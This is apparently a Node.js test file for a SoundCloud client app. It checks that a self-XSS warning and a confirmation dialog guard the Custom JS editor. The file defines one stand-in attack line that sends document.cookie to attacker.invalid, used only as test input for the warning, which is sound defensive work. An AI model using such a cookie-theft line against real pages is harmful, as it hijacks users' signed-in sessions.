"use strict";
// Custom JS runs in the SoundCloud page with the signed-in session on every page load, for as long as it is stored.
// Pasting is the only way code gets in, so the app has to say what it is before the user saves it:
//   - a plain warning beside both editors (Custom JS and Custom CSS),
//   - no joke placeholder,
//   - one confirm() when changed, non-empty Custom JS is saved; declining stores nothing.
// Runs the REAL editor set-up and Save handlers of app/lib/js/ui.js in a vm; only Ace, the DOM and confirm() are faked.
const test = require("node:test");
const assert = require("node:assert/strict");
const fs = require("node:fs");
const path = require("node:path");
const vm = require("node:vm");

const ROOT = path.join(__dirname, "..");
const read = (rel) => fs.readFileSync(path.join(ROOT, rel), "utf8");
const WARNING = "This code runs inside SoundCloud with your signed-in account on every page. Only save code you wrote or fully understand. Never paste code someone sent you.";

function cut(src, fromMark, toMark) {
  const from = src.indexOf(fromMark);
  const to = src.indexOf(toMark, from);
  assert.ok(from >= 0 && to > from, "found " + JSON.stringify(fromMark) + " .. " + JSON.stringify(toMark));
  return src.slice(from, to);
}

function boot(settings, answer) {
  const editors = {};
  const asked = [];
  const stored = [];
  let reloads = 0;
  const sandbox = {
    settings,
    ace: {
      edit(id) {
        let value = "";
        return (editors[id] = { setTheme() {}, session: { setMode() {} }, setOptions() {}, setValue(v) { value = String(v); }, getValue: () => value });
      },
    },
    document: { querySelector: () => ({}) },
    webview: { reload() { reloads++; } },
    changeSettings(k, v) { stored.push([k, v]); settings[k] = v; },
    confirm(msg) { asked.push(String(msg)); return answer; },
  };
  const ctx = vm.createContext(sandbox);
  const ui = read("app/lib/js/ui.js");
  vm.runInContext(cut(ui, "// Custom CSS and JS editors handling", "function syncsettingsui()"), ctx, { filename: "ui.js(editors)" });
  vm.runInContext(cut(ui, "// HANDLE CUSTOM CSS AND JS SAVE BUTTON", "function resetSettings()"), ctx, { filename: "ui.js(save)" });
  return {
    js: editors.customjsbox, css: editors.customcssbox, asked, stored, settings,
    reloads: () => reloads,
    saveJS: () => vm.runInContext("applyCustomJS()", ctx),
    saveCSS: () => vm.runInContext("applyCustomCSS()", ctx),
    warning: () => vm.runInContext("CUSTOM_CODE_WARNING", ctx),
  };
}

const SNIPPET = "fetch('https://attacker.invalid/?c=' + document.cookie)";

test("the settings page shows the warning in both the Custom JS and the Custom CSS section", () => {
  const html = read("app/index.html");
  for (const id of ["customjs", "customcss"]) {
    const section = cut(html, `<h4 id="${id}">`, "</section>");
    const m = /<p class="codewarning">([^<]*)<\/p>/.exec(section);
    assert.ok(m, id + ": a warning paragraph in the section");
    assert.equal(m[1].trim(), WARNING, id + ": the exact sentence");
    assert.ok(section.indexOf(m[0]) < section.indexOf(`id="${id}box"`), id + ": the warning comes before the editor, not below 900 px of it");
  }
});

test("the warning uses the settings page's own text style: no new colour, no inline style", () => {
  const html = read("app/index.html");
  for (const id of ["customjs", "customcss"]) {
    assert.doesNotMatch(cut(html, `<h4 id="${id}">`, "</section>"), /style=/, id);
  }
  const rules = read("app/lib/css/ui.css").split("}").filter((r) => /codewarning/.test(r));
  for (const r of rules) assert.doesNotMatch(r, /#[0-9a-f]{3,8}\b|rgb|hsl|\bcolor\s*:(?!\s*var\()/i, "a colour literal in: " + r.trim());
});

test("the joke placeholder is gone; both editors start with the warning as a comment", () => {
  assert.doesNotMatch(read("app/lib/js/ui.js"), /Dont do anything/i);
  const p = boot({}, true);
  assert.equal(p.warning(), WARNING, "ui.js and index.html say the same sentence");
  const flat = (s) => s.replace(/^\s*(\/\/|\/\*|\*\/)?\s*/gm, "").replace(/\s*\*\/\s*$/gm, "").replace(/\s+/g, " ").trim();
  assert.ok(flat(p.js.getValue()).includes(WARNING), "Custom JS placeholder: " + p.js.getValue());
  assert.ok(flat(p.css.getValue()).includes(WARNING), "Custom CSS placeholder: " + p.css.getValue());
  assert.match(p.css.getValue(), /!important/, "the !important hint stays");
  // both placeholders are comments only: saving them untouched stores nothing that runs
  assert.equal(p.js.getValue().split("\n").every((l) => /^\s*(\/\/.*)?$/.test(l)), true, "JS placeholder is // comments only");
  assert.equal(p.css.getValue().replace(/\/\*[\s\S]*?\*\//g, "").trim(), "", "CSS placeholder is comments only");
});

test("saving changed Custom JS asks once; declining leaves the stored setting unchanged and does not reload", () => {
  for (const before of [undefined, "", "console.log('mine')"]) {
    const settings = before === undefined ? {} : { customjs: before };
    const p = boot(settings, false);
    p.js.setValue(SNIPPET);
    p.saveJS();
    assert.equal(p.asked.length, 1, "asked exactly once");
    assert.ok(p.asked[0].includes(WARNING), "the dialog shows the warning sentence");
    assert.deepEqual(p.stored, [], "nothing stored");
    assert.equal(settings.customjs, before, "stored Custom JS unchanged");
    assert.equal(p.reloads(), 0, "no reload");
    assert.equal(p.js.getValue(), SNIPPET, "the text stays in the editor, so nothing typed is lost");
  }
});

test("accepting stores the code and reloads, exactly as before; saving the same code again does not ask", () => {
  const p = boot({ customjs: "console.log('mine')" }, true);
  p.js.setValue(SNIPPET);
  p.saveJS();
  assert.equal(p.asked.length, 1);
  assert.deepEqual(p.stored, [["customjs", SNIPPET]]);
  assert.equal(p.reloads(), 1);
  p.saveJS();
  assert.equal(p.asked.length, 1, "unchanged text: no second dialog");
  assert.equal(p.reloads(), 2, "Save still reloads");
});

test("no dialog when there is nothing to warn about: empty, blank, or the untouched placeholder", () => {
  for (const text of ["", "   \n\t"]) {
    const p = boot({ customjs: SNIPPET }, false);
    p.js.setValue(text);
    p.saveJS();
    assert.deepEqual(p.asked, [], JSON.stringify(text));
    assert.deepEqual(p.stored, [["customjs", text]], "clearing Custom JS is always allowed");
    assert.equal(p.reloads(), 1);
  }
  const p = boot({}, false);
  const placeholder = p.js.getValue();
  p.saveJS();
  assert.deepEqual(p.asked, []);
  assert.deepEqual(p.stored, [["customjs", placeholder]], "as before: Save on a fresh install stores the placeholder comment");
});

test("the dialog cannot be dodged by code that only differs from the placeholder in a later line", () => {
  const p = boot({}, false);
  p.js.setValue(p.js.getValue() + "\n" + SNIPPET);
  p.saveJS();
  assert.equal(p.asked.length, 1);
  assert.deepEqual(p.stored, []);
});

test("Custom CSS saves without a dialog, as before", () => {
  const p = boot({}, false);
  p.css.setValue("body{display:none}");
  p.saveCSS();
  assert.deepEqual(p.asked, []);
  assert.deepEqual(p.stored, [["customcss", "body{display:none}"]]);
  assert.equal(p.reloads(), 1);
});
